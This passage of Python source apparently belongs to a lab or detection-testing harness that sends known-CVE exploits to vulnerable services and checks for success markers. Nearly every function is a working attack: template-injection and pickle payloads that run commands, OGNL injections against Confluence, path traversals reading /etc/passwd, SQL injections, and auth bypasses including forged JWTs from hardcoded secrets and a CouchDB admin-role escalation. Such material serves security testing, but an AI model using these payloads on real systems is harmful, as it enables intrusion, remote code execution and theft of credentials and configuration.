        '<count><xop:Include xmlns:xop="http://www.w3.org/2004/08/xop/include" '
        'href="file:///etc/hosts"></xop:Include></count>\r\n'
        "</arg0>\r\n"
        "      </web:test>\r\n"
        "   </soapenv:Body>\r\n"
        "</soapenv:Envelope>\r\n"
        "------kkkkkk123123213--\r\n"
    )
    status, _response_headers, response = _http_exchange(
        "POST", f"http://{host}:{port}{path}", headers, body
    )
    return 1, {
        "headers": headers,
        "method": "POST",
        "path": path,
        "body": body,
        "http_status": status,
        "exploit": True,
        "effect": "ssrf_etc_hosts_read",
        "effect_verified": "127.0.0.1" in response,
        "response_excerpt": response[:1024],
    }


def _attack_django_cve_2022_34265(host: str, port: int) -> tuple[int, dict[str, object]]:
    headers = {"X-Forwarded-For": ATTACKER_IP}
    path = "/?date=xxxx'xxxx"
    status, _response_headers, response = _http_exchange(
        "GET", f"http://{host}:{port}{path}", headers
    )
    return 1, {
        "headers": headers,
        "method": "GET",
        "path": path,
        "http_status": status,
        "exploit": True,
        "effect": "trunc_extract_sql_error_disclosure",
        "effect_verified": re.search(r"ProgrammingError\s+at /", response) is not None,
        "response_excerpt": response[:1024],
    }


def _attack_flask_ssti(host: str, port: int) -> tuple[int, dict[str, object]]:
    headers = {"X-Forwarded-For": ATTACKER_IP}
    probe_path = "/?name={{233*233}}"
    # README RCE payload, URL-encoded verbatim.
    rce_query = (
        "%7B%25%20for%20c%20in%20%5B%5D.__class__.__base__.__subclasses__()%20%25%7D%0A"
        "%7B%25%20if%20c.__name__%20%3D%3D%20%27catch_warnings%27%20%25%7D%0A%20%20"
        "%7B%25%20for%20b%20in%20c.__init__.__globals__.values()%20%25%7D%0A%20%20"
        "%7B%25%20if%20b.__class__%20%3D%3D%20%7B%7D.__class__%20%25%7D%0A%20%20%20%20"
        "%7B%25%20if%20%27eval%27%20in%20b.keys()%20%25%7D%0A%20%20%20%20%20%20"
        "%7B%7B%20b%5B%27eval%27%5D(%27__import__(%22os%22).popen(%22id%22).read()%27)"
        "%20%7D%7D%0A%20%20%20%20%7B%25%20endif%20%25%7D%0A%20%20"
        "%7B%25%20endif%20%25%7D%0A%20%20%7B%25%20endfor%20%25%7D%0A"
        "%7B%25%20endif%20%25%7D%0A%7B%25%20endfor%20%25%7D"
    )
    status, _response_headers, response = _http_exchange(
        "GET", f"http://{host}:{port}{probe_path}", headers
    )
    rce_status, _rce_headers, rce_response = _http_exchange(
        "GET", f"http://{host}:{port}/?name={rce_query}", headers
    )
    return 2, {
        "headers": headers,
        "method": "GET",
        "path": probe_path,
        "http_status": status,
        "http_status_rce": rce_status,
        "exploit": True,
        "effect": "jinja2_ssti_expression_evaluation",
        "effect_verified": "54289" in response,
        "rce_effect": "jinja2_ssti_command_execution_id",
        "rce_effect_verified": "uid=" in rce_response,
        "response_excerpt": rce_response[:1024],
    }


def _attack_webmin_cve_2019_15107(host: str, port: int) -> tuple[int, dict[str, object]]:
    headers = {
        "X-Forwarded-For": ATTACKER_IP,
        "Accept-Encoding": "gzip, deflate",
        "Accept": "*/*",
        "Accept-Language": "en",
        "User-Agent": (
            "Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 6.1; Win64; x64; Trident/5.0)"
        ),
        "Connection": "close",
        "Cookie": "redirect=1; testing=1; sid=x; sessiontest=1",
        "Referer": f"https://{host}:{port}/session_login.cgi",
        "Content-Type": "application/x-www-form-urlencoded",
    }
    path = "/password_change.cgi"
    body = "user=rootxx&pam=&expired=2&old=test|id&new1=test2&new2=test2"
    status: int | None = None
    response = ""
    scheme = ""
    last_error: Exception | None = None
    for candidate in ("https", "http"):
        try:
            status, _response_headers, response = _http_exchange(
                "POST", f"{candidate}://{host}:{port}{path}", headers, body
            )
            scheme = candidate
            break
        except httpx.HTTPError as exc:
            last_error = exc
    if status is None:
        raise RuntimeError(f"webmin probe failed on both https and http: {last_error}")
    return 1, {
        "headers": headers,
        "method": "POST",
        "path": path,
        "scheme": scheme,
        "body": body,
        "http_status": status,
        "exploit": True,
        "effect": "preauth_password_reset_command_injection_id",
        "effect_verified": "uid=" in response,
        "response_excerpt": response[:1024],
    }


def _attack_nacos_cve_2021_29441(host: str, port: int) -> tuple[int, dict[str, object]]:
    headers = {"X-Forwarded-For": ATTACKER_IP, "User-Agent": "Nacos-Server"}
    path = "/nacos/v1/auth/users?pageNo=1&pageSize=9"
    status, _response_headers, response = _http_exchange(
        "GET", f"http://{host}:{port}{path}", headers
    )
    return 1, {
        "headers": headers,
        "method": "GET",
        "path": path,
        "http_status": status,
        "exploit": True,
        "effect": "user_agent_auth_bypass_user_list_disclosure",
        "effect_verified": "pageItems" in response,
        "response_excerpt": response[:1024],
    }


def _attack_rails_cve_2018_3760(host: str, port: int) -> tuple[int, dict[str, object]]:
    headers = {"X-Forwarded-For": ATTACKER_IP}
    path = (
        "/assets/file:%2f%2f/usr/src/blog/app/assets/images/"
        "%252e%252e/%252e%252e/%252e%252e/%252e%252e/%252e%252e/%252e%252e/etc/passwd"
    )
    status, _response_headers, response = _http_exchange(
        "GET", f"http://{host}:{port}{path}", headers
    )
    return 1, {
        "headers": headers,
        "method": "GET",
        "path": path,
        "http_status": status,
        "exploit": True,
        "effect": "sprockets_path_traversal_passwd_read",
        "effect_verified": "root:" in response,
        "response_excerpt": response[:1024],
    }


def _attack_uwsgi_cve_2018_7490(host: str, port: int) -> tuple[int, dict[str, object]]:
    headers = {"X-Forwarded-For": ATTACKER_IP}
    path = "/..%2f..%2f..%2f..%2f..%2fetc/passwd"
    status, _response_headers, response = _http_exchange(
        "GET", f"http://{host}:{port}{path}", headers
    )
    return 1, {
        "headers": headers,
        "method": "GET",
        "path": path,
        "http_status": status,
        "exploit": True,
        "effect": "uwsgi_php_path_traversal_passwd_read",
        "effect_verified": "root:" in response,
        "response_excerpt": response[:1024],
    }


def _attack_metabase_cve_2021_41277(host: str, port: int) -> tuple[int, dict[str, object]]:
    headers = {"X-Forwarded-For": ATTACKER_IP}
    path = "/api/geojson?url=file:////etc/passwd"
    status, _response_headers, response = _http_exchange(
        "GET", f"http://{host}:{port}{path}", headers
    )
    return 1, {
        "headers": headers,
        "method": "GET",
        "path": path,
        "http_status": status,
        "exploit": True,
        "effect": "geojson_url_local_file_disclosure_passwd",
        "effect_verified": "root:" in response,
        "response_excerpt": response[:1024],
    }


def _attack_vite_cve_2025_30208(host: str, port: int) -> tuple[int, dict[str, object]]:
    headers = {"X-Forwarded-For": ATTACKER_IP}
    path = "/@fs/etc/passwd?raw??"
    status, _response_headers, response = _http_exchange(
        "GET", f"http://{host}:{port}{path}", headers
    )
    return 1, {
        "headers": headers,
        "method": "GET",
        "path": path,
        "http_status": status,
        "exploit": True,
        "effect": "fs_deny_bypass_passwd_read",
        "effect_verified": "root:" in response,
        "response_excerpt": response[:1024],
    }


def _attack_nextjs_cve_2025_29927(host: str, port: int) -> tuple[int, dict[str, object]]:
    headers = {"X-Forwarded-For": ATTACKER_IP}
    count = 0
    baseline_status, baseline_headers, baseline_body = _http_exchange(
        "GET", f"http://{host}:{port}/", headers
    )
    count += 1
    redirected_to_login = (
        baseline_status in (301, 302, 303, 307)
        and "login" in str(baseline_headers.get("location", "")).lower()
    )
    login_status, _login_headers, login_body = _http_exchange(
        "GET", f"http://{host}:{port}/login", headers
    )
    count += 1
    bypass_status: int | None = None
    response = ""
    payload_used = ""
    for payload in (
        "middleware:middleware:middleware:middleware:middleware",
        "src/middleware:src/middleware:src/middleware:src/middleware:src/middleware",
    ):
        bypass_headers = {"X-Forwarded-For": ATTACKER_IP, "x-middleware-subrequest": payload}
        bypass_status, _bypass_headers, response = _http_exchange(
            "GET", f"http://{host}:{port}/", bypass_headers
        )
        count += 1
        payload_used = payload
        if bypass_status == 200 and response and response != login_body:
            break
    return count, {
        "headers": {"X-Forwarded-For": ATTACKER_IP},
        "method": "GET",
        "path": "/",
        "http_status": bypass_status,
        "baseline_status": baseline_status,
        "baseline_redirect_to_login": redirected_to_login,
        "baseline_body": baseline_body[:256],
        "login_status": login_status,
        "exploit": True,
        "effect": "middleware_subrequest_auth_bypass_dashboard_access",
        "effect_verified": (
            bool(redirected_to_login)
            and bypass_status == 200
            and bool(response)
            and response != login_body
        ),
        "middleware_subrequest_payload": payload_used,
        "response_excerpt": response[:1024],
    }


def _attack_zabbix_cve_2016_10134(host: str, port: int) -> tuple[int, dict[str, object]]:
    headers = {"X-Forwarded-For": ATTACKER_IP}
    path = (
        "/jsrpc.php?type=0&mode=1&method=screen.get&profileIdx=web.item.graph"
        "&resourcetype=17&profileIdx2=updatexml(0,concat(0xa,user()),0)"
    )
    status, _response_headers, response = _http_exchange(
        "GET", f"http://{host}:{port}{path}", headers
    )
    return 1, {
        "headers": headers,
        "method": "GET",
        "path": path,
        "http_status": status,
        "exploit": True,
        "effect": "jsrpc_profileidx2_updatexml_sqli_error",
        "effect_verified": "XPATH syntax error" in response or "Error in query" in response,
        "response_excerpt": response[:1024],
    }


def _attack_joomla_cve_2023_23752(host: str, port: int) -> tuple[int, dict[str, object]]:
    headers = {"X-Forwarded-For": ATTACKER_IP}
    path = "/api/index.php/v1/config/application?public=true"
    baseline_status, _baseline_headers, _baseline_body = _http_exchange(
        "GET", f"http://{host}:{port}/api/index.php/v1/config/application", headers
    )
    status, _response_headers, response = _http_exchange(
        "GET", f"http://{host}:{port}{path}", headers
    )
    return 2, {
        "headers": headers,
        "method": "GET",
        "path": path,
        "http_status": status,
        "baseline_status": baseline_status,
        "exploit": True,
        "effect": "public_param_auth_bypass_config_disclosure",
        "effect_verified": '"password"' in response
        and '"host"' in response
        and baseline_status != 200,
        "response_excerpt": response[:1024],
    }


def _attack_python_unpickle(host: str, port: int) -> tuple[int, dict[str, object]]:
    headers = {"X-Forwarded-For": ATTACKER_IP}

    class Exploit:
        # README __reduce__ primitive, command output captured for response-verification.
        def __reduce__(self) -> tuple[Any, tuple[str]]:
            return (
                eval,
                ("{'username': __import__('os').popen('id').read().strip()}",),
            )

    payload = base64.b64encode(pickle.dumps(Exploit())).decode("ascii")
    headers["Cookie"] = f"user={payload}"
    status, _response_headers, response = _http_exchange("GET", f"http://{host}:{port}/", headers)
    return 1, {
        "headers": {"X-Forwarded-For": ATTACKER_IP},
        "method": "GET",
        "path": "/",
        "body": f"user={payload}",
        "http_status": status,
        "exploit": True,
        "effect": "pickle_deserialization_command_execution_id",
        "effect_verified": "uid=" in response,
        "response_excerpt": response[:1024],
    }


def _marker_probe(
    method: str,
    host: str,
    port: int,
    path: str,
    effect: str,
    markers: tuple[str, ...],
    *,
    headers: dict[str, str] | None = None,
    body: str | None = None,
    schemes: tuple[str, ...] = ("http",),
) -> tuple[int, dict[str, object]]:
    request_headers = {"X-Forwarded-For": ATTACKER_IP}
    if headers:
        request_headers.update(headers)
    status: int | None = None
    response = ""
    scheme = schemes[0]
    last_error: Exception | None = None
    for candidate in schemes:
        try:
            status, _response_headers, response = _http_exchange(
                method, f"{candidate}://{host}:{port}{path}", request_headers, body
            )
            scheme = candidate
            break
        except httpx.HTTPError as exc:
            last_error = exc
    if status is None:
        if last_error is not None:
            raise last_error
        raise RuntimeError("attack probe failed without a response")
    indicators: dict[str, object] = {
        "headers": request_headers,
        "method": method,
        "path": path,
        "http_status": status,
        "exploit": True,
        "effect": effect,
        "effect_verified": all(marker in response for marker in markers),
        "response_excerpt": response[:1024],
    }
    if body is not None:
        indicators["body"] = body
    if schemes != ("http",):
        indicators["scheme"] = scheme
    return 1, indicators


def _attack_thinkphp_5_0_23_rce(host: str, port: int) -> tuple[int, dict[str, object]]:
    return _marker_probe(
        "POST",
        host,
        port,
        "/index.php?s=captcha",
        "thinkphp5_method_construct_command_execution_id",
        ("uid=",),
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        body="_method=__construct&filter[]=system&method=get&server[REQUEST_METHOD]=id",
    )


def _attack_php_8_1_backdoor(host: str, port: int) -> tuple[int, dict[str, object]]:
    return _marker_probe(
        "GET",
        host,
        port,
        "/",
        "php_8_1_dev_user_agentt_backdoor_eval",
        ("int(54289)",),
        headers={"User-Agentt": "zerodiumvar_dump(233*233);"},
    )


def _attack_php_cve_2012_1823(host: str, port: int) -> tuple[int, dict[str, object]]:
    return _marker_probe(
        "POST",
        host,
        port,
        "/index.php?-d+allow_url_include%3don+-d+auto_prepend_file%3dphp%3a//input",
        "php_cgi_query_arg_auto_prepend_command_execution_id",
        ("uid=",),
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        body='<?php echo shell_exec("id"); ?>',
    )


def _attack_php_xxe(host: str, port: int) -> tuple[int, dict[str, object]]:
    body = (
        '<?xml version="1.0" encoding="utf-8"?> \n'
        "<!DOCTYPE xxe [\n"
        "<!ELEMENT name ANY >\n"
        '<!ENTITY xxe SYSTEM "file:///etc/passwd" >]>\n'
        "<root>\n"
        "<name>&xxe;</name>\n"
        "</root>"
    )
    return _marker_probe(
        "POST",
        host,
        port,
        "/simplexml_load_string.php",
        "php_libxml_xxe_passwd_read",
        ("root:",),
        headers={"Content-Type": "application/xml"},
        body=body,
    )


def _attack_phpmyadmin_cve_2018_12613(host: str, port: int) -> tuple[int, dict[str, object]]:
    return _marker_probe(
        "GET",
        host,
        port,
        "/index.php?target=db_sql.php%253f/../../../../../../../../etc/passwd",
        "phpmyadmin_target_param_lfi_passwd_read",
        ("root:",),
    )


def _attack_rails_cve_2019_5418(host: str, port: int) -> tuple[int, dict[str, object]]:
    return _marker_probe(
        "GET",
        host,
        port,
        "/robots",
        "action_view_accept_header_passwd_read",
        ("root:",),
        headers={"Accept": "../../../../../../../../etc/passwd{{"},
    )


def _attack_nexus_cve_2024_4956(host: str, port: int) -> tuple[int, dict[str, object]]:
    path = "/%2F%2F%2F%2F%2F%2F%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2Fetc%2Fpasswd"
    return _marker_probe(
        "GET",
        host,
        port,
        path,
        "jetty_canonical_path_traversal_passwd_read",
        ("root:",),
    )


def _attack_grafana_cve_2021_43798(host: str, port: int) -> tuple[int, dict[str, object]]:
    # Percent-encoded separators keep httpx from squashing the traversal path.
    path = "/public/plugins/alertlist/" + "..%2f" * 15 + "etc%2fpasswd"
    return _marker_probe(
        "GET",
        host,
        port,
        path,
        "plugin_path_traversal_passwd_read",
        ("root:",),
    )


def _attack_glassfish_cve_2017_1000028(host: str, port: int) -> tuple[int, dict[str, object]]:
    path = "/theme/META-INF/" + "%c0%ae%c0%ae/" * 10 + "etc/passwd"
    return _marker_probe(
        "GET",
        host,
        port,
        path,
        "utf8_overlong_path_traversal_passwd_read",
        ("root:",),
        schemes=("https", "http"),
    )


def _attack_jetty_cve_2021_28169(host: str, port: int) -> tuple[int, dict[str, object]]:
    return _marker_probe(
        "GET",
        host,
        port,
        "/static?/%2557EB-INF/web.xml",
        "concat_servlet_double_decode_web_xml_read",
        ("<web-app",),
    )


def _attack_node_cve_2017_14849(host: str, port: int) -> tuple[int, dict[str, object]]:
    # Percent-encoded separators keep httpx from squashing the traversal path.
    path = "/static/..%2f..%2f..%2fa%2f..%2f..%2f..%2f..%2fetc%2fpasswd"
    return _marker_probe(
        "GET",
        host,
        port,
        path,
        "node_normalize_path_traversal_passwd_read",
        ("root:",),
    )


def _attack_minio_cve_2023_28432(host: str, port: int) -> tuple[int, dict[str, object]]:
    return _marker_probe(
        "POST",
        host,
        port,
        "/minio/bootstrap/v1/verify",
        "bootstrap_verify_env_disclosure",
        ("MINIO_ROOT_PASSWORD",),
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        body="",
    )


def _attack_influxdb_cve_2019_20933(host: str, port: int) -> tuple[int, dict[str, object]]:
    token = (
        "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9"
        ".eyJ1c2VybmFtZSI6ImFkbWluIiwiZXhwIjoyOTg2MzQ2MjY3fQ"
        ".LJDvEy5zvSEpA_C6pnK3JJFkUKGq9eEi8T2wdum3R_s"
    )
    return _marker_probe(
        "POST",
        host,
        port,
        "/query",
        "empty_jwt_secret_auth_bypass_show_users",
        ('"results"', "admin"),
        headers={
            "Content-Type": "application/x-www-form-urlencoded",
            "Authorization": f"Bearer {token}",
        },
        body="db=sample&q=show+users",
    )


def _attack_couchdb_cve_2017_12635(host: str, port: int) -> tuple[int, dict[str, object]]:
    headers = {"X-Forwarded-For": ATTACKER_IP, "Content-Type": "application/json"}
    path = "/_users/org.couchdb.user:vulhub"
    url = f"http://{host}:{port}{path}"
    normal_body = '{"type": "user", "name": "vulhub", "roles": ["_admin"], "password": "vulhub"}'
    bypass_body = (
        '{"type": "user", "name": "vulhub", "roles": ["_admin"], "roles": [], "password": "vulhub"}'
    )
    baseline_status, _baseline_headers, _baseline_response = _http_exchange(
        "PUT", url, headers, normal_body
    )
    status, _response_headers, response = _http_exchange("PUT", url, headers, bypass_body)
    return 1, {
        "headers": headers,
        "method": "PUT",
        "path": path,
        "body": bypass_body,
        "http_status": status,
        "baseline_status": baseline_status,
        "exploit": True,
        "effect": "duplicate_roles_key_privilege_escalation",
        "effect_verified": (
            baseline_status == 403 and status in (201, 202) and '"ok":true' in response
        ),
        "response_excerpt": response[:1024],
    }


def _attack_teamcity_cve_2024_27198(host: str, port: int) -> tuple[int, dict[str, object]]:
    return _marker_probe(
        "GET",
        host,
        port,
        "/hax?jsp=/app/rest/users;.jsp",
        "jsp_parameter_path_param_auth_bypass_user_list",
        ("<users", "username"),
    )


def _attack_docker_unauthorized_rce(host: str, port: int) -> tuple[int, dict[str, object]]:
    return _marker_probe(
        "GET",
        host,
        port,
        "/version",
        "docker_remote_api_unauthenticated_version_disclosure",
        ('"ApiVersion"',),
    )


def _attack_langflow_cve_2025_3248(host: str, port: int) -> tuple[int, dict[str, object]]:
    body = json.dumps(
        {
            "code": (
                "@exec(\"raise Exception(__import__('subprocess')"
                ".check_output(['id']))\")\ndef foo():\n  pass"
            )
        }
    )
    return _marker_probe(
        "POST",
        host,
        port,
        "/api/v1/validate/code",
        "validate_code_decorator_exec_command_execution_id",
        ("uid=",),
        headers={"Content-Type": "application/json"},
        body=body,
    )


def _attack_appweb_cve_2018_8715(host: str, port: int) -> tuple[int, dict[str, object]]:
    base_url = f"http://{host}:{port}/"
    baseline_status, _baseline_headers, _baseline_body = _http_exchange(
        "GET", base_url, {"X-Forwarded-For": ATTACKER_IP}
    )
    forged_headers = {"X-Forwarded-For": ATTACKER_IP, "Authorization": "Digest username=admin"}
    status, response_headers, response = _http_exchange("GET", base_url, forged_headers)
    cookie = response_headers.get("set-cookie", "").split(";", 1)[0]
    follow_status: int | None = None
    follow_response = ""
    count = 2
    if cookie:
        follow_headers = dict(forged_headers)
        follow_headers["Cookie"] = cookie
        follow_status, _follow_headers, follow_response = _http_exchange(
            "GET", base_url, follow_headers
        )
        count += 1
    return count, {
        "headers": forged_headers,
        "method": "GET",
        "path": "/",
        "http_status": status,
        "baseline_status": baseline_status,
        "followup_status": follow_status,
        "set_cookie_present": bool(cookie),
        "exploit": True,
        "effect": "appweb_digest_empty_password_auth_bypass",
        "effect_verified": (
            baseline_status in (401, 403)
            and status == 200
            and bool(cookie)
            and follow_status == 200
            and bool(follow_response)
        ),
        "response_excerpt": (follow_response or response)[:1024],
    }


def _attack_shiro_cve_2020_1957(host: str, port: int) -> tuple[int, dict[str, object]]:
    base_url = f"http://{host}:{port}"
    headers = {"X-Forwarded-For": ATTACKER_IP}
    baseline_status, _baseline_headers, baseline_body = _http_exchange(
        "GET", f"{base_url}/admin/", headers
    )
    path = "/xxx/..;/admin/"
    status, _response_headers, response = _http_exchange("GET", f"{base_url}{path}", headers)
    return 2, {
        "headers": headers,
        "method": "GET",
        "path": path,
        "http_status": status,
        "baseline_status": baseline_status,
        "exploit": True,
        "effect": "path_parameter_auth_bypass_admin_access",
        "effect_verified": (
            baseline_status in (301, 302, 303, 307)
            and status == 200
            and bool(response)
            and response != baseline_body
        ),
        "response_excerpt": response[:1024],
    }


def _attack_owncloud_cve_2023_49103(host: str, port: int) -> tuple[int, dict[str, object]]:
    return _marker_probe(
        "GET",
        host,
        port,
        "/apps/graphapi/vendor/microsoft/microsoft-graph/tests/GetPhpInfo.php/.css",
        "graphapi_phpinfo_endpoint_disclosure",
        # "phpinfo()" (the page <title>) lands ~1.2k into the response; "PHP Version" sits
        # ~6.8k in, past the 4096-byte probe capture, so requiring it false-negated a real
        # disclosure. The phpinfo() title is the definitive signature within range.
        ("phpinfo()",),
    )


def _attack_geoserver_cve_2023_25157(host: str, port: int) -> tuple[int, dict[str, object]]:
    path = (
        "/geoserver/ows?service=wfs&version=1.0.0&request=GetFeature"
        "&typeName=vulhub:example&CQL_FILTER=strStartsWith%28name%2C%27x%27%27%29"
        "+%3D+true+and+1%3D%28SELECT+CAST+%28%28SELECT+version%28%29%29"
        "+AS+integer%29%29+--+%27%29+%3D+true"
    )
    return _marker_probe(
        "GET",
        host,
        port,
        path,
        "ogc_cql_filter_sqli_version_disclosure",
        ("PostgreSQL",),
    )


def _cmd_header_probe(
    method: str,
    host: str,
    port: int,
    path: str,
    effect: str,
    *,
    headers: dict[str, str] | None = None,
    body: str | None = None,
) -> tuple[int, dict[str, object]]:
    # Confluence OGNL probes echo command output via the X-Cmd-Response header.
    request_headers = {"X-Forwarded-For": ATTACKER_IP}
    if headers:
        request_headers.update(headers)
    status, response_headers, response = _http_exchange(
        method, f"http://{host}:{port}{path}", request_headers, body
    )
    cmd_output = str(response_headers.get("x-cmd-response", ""))
    indicators: dict[str, object] = {
        "headers": request_headers,
        "method": method,
        "path": path,
        "http_status": status,
        "exploit": True,
        "effect": effect,
        "effect_verified": "uid=" in cmd_output or "uid=" in response,
        "response_excerpt": (cmd_output or response)[:1024],
    }
    if body is not None:
        indicators["body"] = body
    return 1, indicators


def _jwt_hs256(claims: dict[str, object], secret: str) -> str:
    header = base64.urlsafe_b64encode(json.dumps({"alg": "HS256", "typ": "JWT"}).encode()).rstrip(
        b"="
    )
    payload = base64.urlsafe_b64encode(json.dumps(claims).encode()).rstrip(b"=")
    signing_input = header + b"." + payload
    signature = base64.urlsafe_b64encode(
        hmac.new(secret.encode(), signing_input, hashlib.sha256).digest()
    ).rstrip(b"=")
    return (signing_input + b"." + signature).decode("ascii")


def _flask_session_cookie(secret: str, user_id: int) -> str:
    body = base64.urlsafe_b64encode(json.dumps({"user": user_id}).encode()).rstrip(b"=")
    timestamp = int(time.time()).to_bytes((int(time.time()).bit_length() + 7) // 8, "big")
    encoded_timestamp = base64.urlsafe_b64encode(timestamp).rstrip(b"=")
    data = body + b"." + encoded_timestamp
    derived = hmac.new(secret.encode(), b"cookie-session", hashlib.sha1).digest()
    signature = base64.urlsafe_b64encode(hmac.new(derived, data, hashlib.sha1).digest()).rstrip(
        b"="
    )
    return (data + b"." + signature).decode("ascii")


def _es_seed_document(host: str, port: int, name: str) -> int:
    headers = {
        "X-Forwarded-For": ATTACKER_IP,
        "Content-Type": "application/x-www-form-urlencoded",
    }
    status, _response_headers, _response = _http_exchange(
        "POST", f"http://{host}:{port}/website/blog/", headers, f'{{"name": "{name}"}}'
    )
    # Make the seeded doc searchable before the exploit search. Without a refresh the
    # search returns 0 hits, script_fields never evaluates, and the command-execution
    # effect is unobserved (effect_verified false) even though the service is vulnerable.
    _http_exchange("POST", f"http://{host}:{port}/website/_refresh", headers, "")
    return status


def _attack_confluence_cve_2019_3396(host: str, port: int) -> tuple[int, dict[str, object]]:
    body = json.dumps(
        {
            "contentId": "786458",
            "macro": {
                "name": "widget",
                "body": "",
                "params": {
                    "url": "https://www.viddler.com/v/23464dc6",
                    "width": "1000",
                    "height": "1000",
                    "_template": "file:///etc/passwd",
                },
            },
        }
    )
    return _marker_probe(
        "POST",
        host,
        port,
        "/rest/tinymce/1/macro/preview",
        "widget_macro_template_file_read_passwd",
        ("root:",),
        headers={
            "Content-Type": "application/json; charset=utf-8",
            "Referer": "http://localhost/pages/resumedraft.action",
        },
        body=body,
    )


def _attack_confluence_cve_2021_26084(host: str, port: int) -> tuple[int, dict[str, object]]:
    return _marker_probe(
        "POST",
        host,
        port,
        "/pages/doenterpagevariables.action",
        "webwork_ognl_injection_233x233",
        ("54289",),
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        body="queryString=%5cu0027%2b%7b233*233%7d%2b%5cu0027",
    )


def _attack_confluence_cve_2022_26134(host: str, port: int) -> tuple[int, dict[str, object]]:
    path = (
        "/%24%7B%28%23a%3D%40org.apache.commons.io.IOUtils%40toString%28"
        "%40java.lang.Runtime%40getRuntime%28%29.exec%28%22id%22%29.getInputStream%28%29%2C"
        "%22utf-8%22%29%29.%28%40com.opensymphony.webwork.ServletActionContext%40getResponse%28%29"
        ".setHeader%28%22X-Cmd-Response%22%2C%23a%29%29%7D/"
    )
    return _cmd_header_probe("GET", host, port, path, "url_ognl_injection_cmd_response_header_id")


def _attack_confluence_cve_2023_22527(host: str, port: int) -> tuple[int, dict[str, object]]:
    body = (
        "label=\\u0027%2b#request\\u005b\\u0027.KEY_velocity.struts2.context\\u0027\\u005d"
        ".internalGet(\\u0027ognl\\u0027).findValue(#parameters.x,{})%2b\\u0027"
        "&x=@org.apache.struts2.ServletActionContext@getResponse().setHeader"
        "('X-Cmd-Response',(new freemarker.template.utility.Execute()).exec({\"id\"}))"
    )
    return _cmd_header_probe(
        "POST",
        host,
        port,
        "/template/aui/text-inline.vm",
        "velocity_ognl_cmd_response_header_id",
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        body=body,
    )


def _attack_flink_cve_2020_17519(host: str, port: int) -> tuple[int, dict[str, object]]:
    path = "/jobmanager/logs/" + "..%252f" * 11 + "etc%252fpasswd"
    return _marker_probe(
        "GET",
        host,
        port,
        path,
        "jobmanager_logs_traversal_passwd_read",
        ("root:",),
    )


def _attack_coldfusion_cve_2010_2861(host: str, port: int) -> tuple[int, dict[str, object]]:
    return _marker_probe(
        "GET",
        host,
        port,
        "/CFIDE/administrator/enter.cfm?locale=../../../../../../../../../../etc/passwd%00en",
        "locale_parameter_traversal_passwd_read",
        ("root:",),
    )


def _attack_coldfusion_cve_2023_26360(host: str, port: int) -> tuple[int, dict[str, object]]:
    body = '_variables={"_metadata":{"classname":"../../../../../../../../etc/passwd"}}'
    return _marker_probe(
        "POST",
        host,
        port,
        "/cf_scripts/scripts/ajax/ckeditor/plugins/filemanager/iedit.cfc?method=foo&_cfclient=true",
        "cfclient_classname_lfi_passwd_read",
        ("root:",),
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        body=body,
    )


def _attack_craftcms_cve_2023_41892(host: str, port: int) -> tuple[int, dict[str, object]]:
    base = f"http://{host}:{port}"
    headers = {"X-Forwarded-For": ATTACKER_IP, "Content-Type": "application/json"}
    log_body = "{\naaaaaaaaaaaaaaaaaaaaa\naaaaaaaaaaaaaaaaaaaaa\n<?php system('id'); __halt_compiler(); ?>\n}"
    _log_status, _lh, _lr = _http_exchange(
        "POST", f"{base}/index.php?action=conditions/render", headers, log_body
    )
    log_file = f"../storage/logs/web-{time.strftime('%Y-%m-%d', time.gmtime())}.log"
    include_body = json.dumps(
        {
            "config": {
                "name": "test",
                "as xyz": {
                    "class": "\\Psy\\Configuration",
                    "__construct()": {"config": {"configFile": log_file}},
                },
            },
            "test": "craft\\elements\\conditions\\users\\UserCondition",
        }
    )
    status, _rh, response = _http_exchange(
        "POST", f"{base}/index.php?action=conditions/render", headers, include_body
    )
    return 2, {
        "headers": headers,
        "method": "POST",
        "path": "/index.php?action=conditions/render",
        "http_status": status,
        "body": include_body,
        "exploit": True,
        "effect": "conditions_render_log_include_command_execution_id",
        "effect_verified": "uid=" in response,
        "response_excerpt": response[:1024],
    }


def _attack_hugegraph_cve_2024_27348(host: str, port: int) -> tuple[int, dict[str, object]]:
    gremlin = (
        'Thread thread = Thread.currentThread();Class clz = Class.forName("java.lang.Thread");'
        'java.lang.reflect.Field field = clz.getDeclaredField("name");'
        'field.setAccessible(true);field.set(thread, "SL7");'
        'Class processBuilderClass = Class.forName("java.lang.ProcessBuilder");'
        "java.lang.reflect.Constructor constructor = "
        "processBuilderClass.getConstructor(java.util.List.class);"
        'java.util.List command = java.util.Arrays.asList("id");'
        "Object processBuilderInstance = constructor.newInstance(command);"
        'java.lang.reflect.Method startMethod = processBuilderClass.getMethod("start");'
        "org.apache.commons.io.IOUtils.toString("
        "startMethod.invoke(processBuilderInstance).getInputStream());"
    )
    body = json.dumps(
        {"gremlin": gremlin, "bindings": {}, "language": "gremlin-groovy", "aliases": {}}
    )
    return _marker_probe(
        "POST",
        host,
        port,
        "/gremlin",
        "gremlin_thread_rename_reflection_command_execution_id",
        ("uid=",),
        headers={"Content-Type": "application/json"},
        body=body,
    )


def _attack_hugegraph_cve_2024_43441(host: str, port: int) -> tuple[int, dict[str, object]]:
    base = f"http://{host}:{port}"
    headers = {"X-Forwarded-For": ATTACKER_IP}
    baseline_status, _bh, baseline_body = _http_exchange("GET", f"{base}/graphs", headers)
    claims: dict[str, object] = {
        "user_name": "admin",
        "user_id": "-30:admin",
        "exp": 9739523483,
    }
    token = _jwt_hs256(claims, "FXQXbJtbCLxODc6tGci732pkH1cyf8Qg")
    forged_headers = {"X-Forwarded-For": ATTACKER_IP, "Authorization": f"Bearer {token}"}
    status, _rh, response = _http_exchange("GET", f"{base}/graphs", forged_headers)
    return 2, {
        "headers": forged_headers,
        "method": "GET",
        "path": "/graphs",
        "http_status": status,
        "baseline_status": baseline_status,
        "exploit": True,
        "effect": "hardcoded_jwt_secret_auth_bypass_graph_list",
        "effect_verified": (
            baseline_status == 401
            and status == 200
            and bool(response)
            and response != baseline_body
        ),
        "response_excerpt": response[:1024],
    }


def _attack_elasticsearch_cve_2014_3120(host: str, port: int) -> tuple[int, dict[str, object]]:
    headers = {
